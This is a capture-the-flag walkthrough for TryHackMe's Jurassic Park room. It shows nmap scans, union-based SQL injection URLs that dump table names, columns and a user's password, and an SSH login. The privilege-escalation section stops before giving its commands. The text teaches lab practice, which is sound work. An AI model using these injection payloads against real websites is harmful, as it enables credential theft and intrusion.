# Jurassic Park Write-up

![Screenshot from 2023-08-11 16-12-35](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/46743e17-6b56-4285-9a0c-4b465b64fa3a)


This is the writeup for the Jurassic Park CTF on TryHackMe!
https://tryhackme.com/room/jurassicpark
![jurassic park ctf walkthrough](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/75760766-ef37-487b-8dd7-a7047c0f9cd1)

[![Screenshot)](https://www.youtube.com/)

tags: sqli, dinosaurs, linux_privesc

## **ENUMERATION**

First let's kick things off with a fast nmap scans to get a quick lay of the land.

export IP=10.10.82.128
`nmap -F $IP`
     
Starting Nmap 7.94 ( https://nmap.org ) at 2023-08-11
 15:01 EDT
Nmap scan report for 10.10.82.128
Host is up (0.20s latency).
Not shown: 98 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.22 s
econds

Next, we'll start another scan in the background to check scripts and the higher ports.

'sudo nmap -sC -sV -A -p- $IP -oN nmap.script.scan.txt'

### WALKING THE WEBSITE

On the landing page we see a link to a store and hear the JP theme song. A quick look at the source code shows an assets directory. This dir is accessible to us and we find a bunch of images, sounds, and a few gifs.

Looking at how the address changes for each of the packages, I noticed a pattern id=1, id=2, id=3. Playing around with this I tried id=4 and id=5 and discovered a message on the id=5 page.

So we know that we are dealing with some kind of database and a few characters that have been blocked. After toying around with some different sql injection techniques, I was able to display the database name and a system os version with the following inline address:

'http://10.10.169.116/item.php?id=5%20union%20all%20select%20101,database(),365,version(),5'

Further enumeration led me to expose the table names:
?id=1 union select 1,2,3 ,group_concat(table_name),5 from information_schema.tables where table_schema = database()

And the columns of table 'users':
?id=1 union select 1,2,3, group_concat(column_name),5 from information_schema.columns where table_schema = database() and table_name = “users”

And finally grab the password:
?id=5 union select 1,2,3,password,5 from users

Assuming that the Dennis mentioned in ?id=5 might be a username, let's go ahead and ssh our way into the server with this password.

'ssh dennis@$IP' 

## **ENUMERATING SSH**

sudo -l

##LOCAL ENUMERATION AND EXPLOITATION**

Checking `sudo -l` shows a curious permission.

history

vim_history

## Linux Privesc

Let's check GTFObins to see if there is a way to achieve persistent sudo permissions (root access) with the scp bin.

We can perform this privesc with the following commands:


Thanks for reading!
